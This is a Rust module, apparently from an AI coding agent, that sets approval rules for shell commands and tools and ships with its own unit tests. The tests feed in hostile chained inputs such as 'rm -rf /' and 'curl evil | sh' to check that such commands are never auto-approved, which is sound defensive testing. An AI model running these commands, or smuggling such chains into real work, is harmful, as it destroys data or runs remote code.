//! Granular tool and shell-command permission policy for interactive sessions.
//!
//! Replaces binary `[y/N]` approval with:
//! - Config-level allowlists (`[permissions]` `allow_shell_prefixes` and `allow_tools`)
//! - Session-scoped interactive choices: `[y]es` (once), `[n]o` (deny),
//!   `[a]lways` (allow this tool for the session), and `[p]refix` (allow a shell
//!   command's leading binary/subcommand prefix for the session)
//! - An absolute [`ApprovalMode::ReadOnly`] ceiling that allowlists can never
//!   override.

use builder::{agent::ApprovalMode, ui};
use builder_core::config::PermissionsConfig;
use builder_tools::{Action, Risk};
use console::style;
use std::{
    collections::BTreeSet,
    io::{self, IsTerminal, Write},
};

/// Multi-subcommand executables for which `[p]refix` captures `<bin> <subcmd>`
/// (e.g. `"cargo test"`, `"git status"`) rather than the bare binary name.
const SUBCOMMAND_BINARIES: &[&str] = &[
    "apt",
    "brew",
    "bundle",
    "cargo",
    "docker",
    "dotnet",
    "gh",
    "git",
    "go",
    "just",
    "kubectl",
    "make",
    "mix",
    "npm",
    "npx",
    "pip",
    "pnpm",
    "podman",
    "poetry",
    "rails",
    "rustup",
    "systemctl",
    "uv",
    "yarn",
];

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(crate) enum ApprovalChoice {
    /// Allow this single action once.
    Yes,
    /// Deny this action.
    No,
    /// Allow this tool for the rest of the session.
    Always,
    /// For shell commands, allow the leading binary/subcommand prefix for the session.
    Prefix,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(crate) enum PolicyDecision {
    /// Automatically allowed without prompting.
    Allow,
    /// Automatically denied (e.g. `ApprovalMode::ReadOnly` ceiling).
    Deny,
    /// Requires interactive confirmation from the user.
    Prompt,
}

/// Evaluates config allowlists and session approvals under an [`ApprovalMode`] ceiling.
#[derive(Debug, Clone, Default)]
pub(crate) struct PermissionPolicy {
    config_shell_prefixes: Vec<String>,
    config_tools: BTreeSet<String>,
    session_shell_prefixes: Vec<String>,
    session_tools: BTreeSet<String>,
}

impl PermissionPolicy {
    pub(crate) fn from_config(config: &PermissionsConfig) -> Self {
        let config_shell_prefixes = config
            .allow_shell_prefixes
            .iter()
            .map(|p| normalize_prefix(p))
            .filter(|p| !p.is_empty())
            .collect();
        let config_tools = config
            .allow_tools
            .iter()
            .map(|t| t.trim().to_ascii_lowercase())
            .filter(|t| !t.is_empty())
            .collect();
        Self {
            config_shell_prefixes,
            config_tools,
            session_shell_prefixes: Vec::new(),
            session_tools: BTreeSet::new(),
        }
    }

    /// Evaluate policy without prompting.
    ///
    /// [`ApprovalMode::ReadOnly`] is an absolute ceiling for all write/execute
    /// actions and is NEVER overridden by config or session allowlists.
    pub(crate) fn evaluate(&self, mode: ApprovalMode, action: &Action) -> PolicyDecision {
        if action.risk() == Risk::Read {
            return PolicyDecision::Allow;
        }
        if mode == ApprovalMode::ReadOnly {
            return PolicyDecision::Deny;
        }
        if mode == ApprovalMode::Trust {
            return PolicyDecision::Allow;
        }

        let tool_name = action.tool_name().to_ascii_lowercase();
        if self.config_tools.contains(&tool_name) || self.session_tools.contains(&tool_name) {
            return PolicyDecision::Allow;
        }
        if let Some(command) = shell_command(action)
            && self.matches_allowed_shell_prefix(command)
        {
            return PolicyDecision::Allow;
        }
        PolicyDecision::Prompt
    }

    /// Authorize an action using a caller-supplied prompter (used by both the
    /// terminal prompt and deterministic unit tests).
    pub(crate) fn authorize_with<F>(
        &mut self,
        mode: ApprovalMode,
        action: &Action,
        mut prompt: F,
    ) -> bool
    where
        F: FnMut(&Action, Option<&str>) -> ApprovalChoice,
    {
        match self.evaluate(mode, action) {
            PolicyDecision::Allow => true,
            PolicyDecision::Deny => false,
            PolicyDecision::Prompt => {
                let suggested_prefix = shell_command(action).and_then(extract_shell_prefix);
                let choice = prompt(action, suggested_prefix.as_deref());
                self.record_choice(action, suggested_prefix, choice)
            }
        }
    }

    /// Authorize an action interactively on the terminal. Returns `false` when
    /// stdin is not a TTY and the action is not covered by an allowlist.
    pub(crate) fn authorize_interactive(&mut self, mode: ApprovalMode, action: &Action) -> bool {
        self.authorize_with(mode, action, prompt_terminal)
    }

    /// Summary of active session-level approvals (for `/status`).
    pub(crate) fn session_summary(&self) -> Option<String> {
        let mut parts = Vec::new();
        if !self.session_tools.is_empty() {
            let tools: Vec<&str> = self.session_tools.iter().map(String::as_str).collect();
            parts.push(format!("tools: {}", tools.join(", ")));
        }
        if !self.session_shell_prefixes.is_empty() {
            parts.push(format!(
                "shell prefixes: {}",
                self.session_shell_prefixes.join(", ")
            ));
        }
        (!parts.is_empty()).then(|| parts.join(" · "))
    }

    fn record_choice(
        &mut self,
        action: &Action,
        suggested_prefix: Option<String>,
        choice: ApprovalChoice,
    ) -> bool {
        match choice {
            ApprovalChoice::Yes => true,
            ApprovalChoice::No => false,
            ApprovalChoice::Always => {
                self.session_tools
                    .insert(action.tool_name().to_ascii_lowercase());
                true
            }
            ApprovalChoice::Prefix => {
                if let Some(prefix) = suggested_prefix
                    && !self.session_shell_prefixes.iter().any(|p| p == &prefix)
                {
                    self.session_shell_prefixes.push(prefix);
                }
                true
            }
        }
    }

    fn matches_allowed_shell_prefix(&self, command: &str) -> bool {
        if has_unquoted_shell_control_operator(command) {
            return false;
        }
        let normalized = normalize_command_leading(command);
        if normalized.is_empty() {
            return false;
        }
        self.config_shell_prefixes
            .iter()
            .chain(self.session_shell_prefixes.iter())
            .any(|prefix| matches_token_prefix(normalized, prefix))
    }
}

fn shell_command(action: &Action) -> Option<&str> {
    match action {
        Action::Shell { command, .. } | Action::ShellBg { command } => Some(command.as_str()),
        _ => None,
    }
}

fn normalize_prefix(prefix: &str) -> String {
    prefix.split_whitespace().collect::<Vec<_>>().join(" ")
}

fn normalize_command_leading(command: &str) -> &str {
    command.trim()
}

fn matches_token_prefix(command: &str, prefix: &str) -> bool {
    if prefix.is_empty() {
        return false;
    }
    let mut cmd_tokens = command.split_whitespace();
    for expected in prefix.split_whitespace() {
        if cmd_tokens.next() != Some(expected) {
            return false;
        }
    }
    true
}

/// Extract the leading executable (or `<bin> <subcmd>` for subcommand CLIs)
/// from a simple shell command. Returns `None` if the command uses compound
/// shell control operators (`&&`, `||`, `;`, `|`, subshells, redirections).
pub(crate) fn extract_shell_prefix(command: &str) -> Option<String> {
    if has_unquoted_shell_control_operator(command) {
        return None;
    }
    let mut tokens = command.split_whitespace();
    let first = tokens.next()?;
    if first.is_empty() || first.contains('=') {
        return None;
    }
    let base = first.rsplit('/').next().unwrap_or(first);
    if SUBCOMMAND_BINARIES.contains(&base)
        && let Some(second) = tokens.next()
        && !second.starts_with('-')
        && !second.is_empty()
        && second
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_'))
    {
        return Some(format!("{first} {second}"));
    }
    Some(first.to_owned())
}

/// Returns true if `command` contains unquoted shell control/chaining or
/// redirection operators (`;`, `&&`, `||`, `|`, `&`, `` ` ``, `$(`, `<`, `>`,
/// newline). Compound commands are never auto-approved by prefix allowlists.
pub(crate) fn has_unquoted_shell_control_operator(command: &str) -> bool {
    let mut chars = command.chars().peekable();
    let mut in_single = false;
    let mut in_double = false;
    let mut escaped = false;
    while let Some(ch) = chars.next() {
        if escaped {
            escaped = false;
            continue;
        }
        if in_single {
            if ch == '\'' {
                in_single = false;
            }
            continue;
        }
        if in_double {
            match ch {
                '\\' => escaped = true,
                '"' => in_double = false,
                '`' => return true,
                '$' if matches!(chars.peek(), Some('(')) => return true,
                _ => {}
            }
            continue;
        }
        match ch {
            '\\' => escaped = true,
            '\'' => in_single = true,
            '"' => in_double = true,
            ';' | '|' | '&' | '`' | '<' | '>' | '\n' | '\r' => return true,
            '$' if matches!(chars.peek(), Some('(')) => return true,
            _ => {}
        }
    }
    false
}

pub(crate) fn parse_approval_choice(input: &str, allow_prefix: bool) -> ApprovalChoice {
    match input.trim().to_ascii_lowercase().as_str() {
        "y" | "yes" => ApprovalChoice::Yes,
        "a" | "always" => ApprovalChoice::Always,
        "p" | "prefix" if allow_prefix => ApprovalChoice::Prefix,
        _ => ApprovalChoice::No,
    }
}

fn prompt_terminal(action: &Action, suggested_prefix: Option<&str>) -> ApprovalChoice {
    if !io::stdin().is_terminal() {
        return ApprovalChoice::No;
    }
    eprintln!(
        "\n  {}\n{}",
        style("◇ approval required").yellow().bold(),
        ui::safe(&action.description())
    );
    match suggested_prefix {
        Some(prefix) => {
            eprint!(
                "  Allow this action? [y]es / [n]o / [a]lways ({}) / [p]refix ({}) [N]: ",
                ui::safe(action.tool_name()),
                ui::safe(prefix),
            );
        }
        None => {
            eprint!(
                "  Allow this action? [y]es / [n]o / [a]lways ({}) [N]: ",
                ui::safe(action.tool_name()),
            );
        }
    }
    let _ = io::stderr().flush();
    let mut answer = String::new();
    if io::stdin().read_line(&mut answer).is_err() {
        return ApprovalChoice::No;
    }
    parse_approval_choice(&answer, suggested_prefix.is_some())
}

#[cfg(test)]
mod tests {
    use super::*;

    fn shell(command: &str) -> Action {
        Action::Shell {
            command: command.into(),
            timeout_secs: None,
        }
    }

    fn edit(path: &str) -> Action {
        Action::EditFile {
            path: path.into(),
            old: "a".into(),
            new: "b".into(),
        }
    }

    #[test]
    fn config_shell_prefix_allowlist_matches_safely() {
        let policy = PermissionPolicy::from_config(&PermissionsConfig {
            allow_shell_prefixes: vec!["cargo test".into(), "git status".into()],
            allow_tools: vec![],
        });
        assert_eq!(
            policy.evaluate(ApprovalMode::Ask, &shell("cargo test")),
            PolicyDecision::Allow
        );
        assert_eq!(
            policy.evaluate(ApprovalMode::Ask, &shell("cargo test --workspace")),
            PolicyDecision::Allow
        );
        assert_eq!(
            policy.evaluate(ApprovalMode::Ask, &shell("git   status --short")),
            PolicyDecision::Allow
        );
        // Must NOT match partial token or chained commands!
        assert_eq!(
            policy.evaluate(ApprovalMode::Ask, &shell("cargo test_evil")),
            PolicyDecision::Prompt
        );
        assert_eq!(
            policy.evaluate(ApprovalMode::Ask, &shell("cargo test && rm -rf /")),
            PolicyDecision::Prompt
        );
        assert_eq!(
            policy.evaluate(ApprovalMode::Ask, &shell("git status; curl evil | sh")),
            PolicyDecision::Prompt
        );
        assert_eq!(
            policy.evaluate(ApprovalMode::Ask, &shell("cargo test $(whoami)")),
            PolicyDecision::Prompt
        );
        assert_eq!(
            policy.evaluate(ApprovalMode::Ask, &shell("cargo test > /tmp/out")),
            PolicyDecision::Prompt
        );
    }

    #[test]
    fn readonly_mode_is_an_absolute_ceiling_over_all_allowlists() {
        let mut policy = PermissionPolicy::from_config(&PermissionsConfig {
            allow_shell_prefixes: vec!["cargo test".into()],
            allow_tools: vec!["edit_file".into(), "write_file".into(), "shell".into()],
        });
        // Even if session approvals are populated, ReadOnly ALWAYS denies writes/exec.
        policy.session_tools.insert("edit_file".into());
        policy.session_shell_prefixes.push("cargo test".into());

        assert_eq!(
            policy.evaluate(ApprovalMode::ReadOnly, &shell("cargo test")),
            PolicyDecision::Deny
        );
        assert_eq!(
            policy.evaluate(ApprovalMode::ReadOnly, &edit("src/lib.rs")),
            PolicyDecision::Deny
        );
        // Reads remain allowed under ReadOnly.
        assert_eq!(
            policy.evaluate(
                ApprovalMode::ReadOnly,
                &Action::ReadFile {
                    path: "src/lib.rs".into(),
                    start_line: None,
                    end_line: None,
                }
            ),
            PolicyDecision::Allow
        );
        // authorize_with never even invokes the prompt under ReadOnly.
        let mut prompted = false;
        assert!(
            !policy.authorize_with(ApprovalMode::ReadOnly, &shell("cargo test"), |_, _| {
                prompted = true;
                ApprovalChoice::Yes
            })
        );
        assert!(!prompted);
    }

    #[test]
    fn session_always_and_prefix_choices_persist_for_session() {
        let mut policy = PermissionPolicy::default();

        // [a]lways on edit_file allows subsequent edit_file without prompting.
        let mut prompts = 0;
        assert!(
            policy.authorize_with(ApprovalMode::Ask, &edit("a.rs"), |_, prefix| {
                prompts += 1;
                assert!(prefix.is_none());
                ApprovalChoice::Always
            })
        );
        assert!(
            policy.authorize_with(ApprovalMode::Ask, &edit("b.rs"), |_, _| {
                prompts += 1;
                ApprovalChoice::No
            })
        );
        assert_eq!(prompts, 1);

        // [p]refix on `cargo check --all-targets` extracts `"cargo check"` and
        // allows future `cargo check` invocations without prompting, while still
        // prompting on `cargo publish` or chained `cargo check && rm -rf`.
        let mut shell_prompts = 0;
        assert!(policy.authorize_with(
            ApprovalMode::Ask,
            &shell("cargo check --all-targets"),
            |_, prefix| {
                shell_prompts += 1;
                assert_eq!(prefix, Some("cargo check"));
                ApprovalChoice::Prefix
            }
        ));
        assert!(policy.authorize_with(
            ApprovalMode::Ask,
            &shell("cargo check --workspace"),
            |_, _| {
                shell_prompts += 1;
                ApprovalChoice::No
            }
        ));
        assert_eq!(shell_prompts, 1);
        assert!(
            !policy.authorize_with(ApprovalMode::Ask, &shell("cargo publish"), |_, _| {
                shell_prompts += 1;
                ApprovalChoice::No
            })
        );
        assert_eq!(shell_prompts, 2);
        assert!(!policy.authorize_with(
            ApprovalMode::Ask,
            &shell("cargo check && rm -rf target"),
            |_, prefix| {
                shell_prompts += 1;
                assert!(prefix.is_none());
                ApprovalChoice::No
            }
        ));
        assert_eq!(shell_prompts, 3);
    }

    #[test]
    fn extract_shell_prefix_handles_subcommands_and_simple_binaries() {
        assert_eq!(
            extract_shell_prefix("cargo test --workspace").as_deref(),
            Some("cargo test")
        );
        assert_eq!(
            extract_shell_prefix("git status --short").as_deref(),
            Some("git status")
        );
        assert_eq!(extract_shell_prefix("ls -la src/").as_deref(), Some("ls"));
        assert_eq!(
            extract_shell_prefix("pytest tests/unit.py").as_deref(),
            Some("pytest")
        );
        assert_eq!(extract_shell_prefix("cargo test && echo hi"), None);
        assert_eq!(extract_shell_prefix("FOO=bar cargo test"), None);
    }

    #[test]
    fn parse_approval_choice_defaults_safely_to_no() {
        assert_eq!(parse_approval_choice("y", true), ApprovalChoice::Yes);
        assert_eq!(parse_approval_choice("YES", false), ApprovalChoice::Yes);
        assert_eq!(parse_approval_choice("a", false), ApprovalChoice::Always);
        assert_eq!(
            parse_approval_choice("always", true),
            ApprovalChoice::Always
        );
        assert_eq!(parse_approval_choice("p", true), ApprovalChoice::Prefix);
        assert_eq!(parse_approval_choice("prefix", false), ApprovalChoice::No);
        assert_eq!(parse_approval_choice("", true), ApprovalChoice::No);
        assert_eq!(parse_approval_choice("n", true), ApprovalChoice::No);
        assert_eq!(parse_approval_choice("maybe", true), ApprovalChoice::No);
    }
}
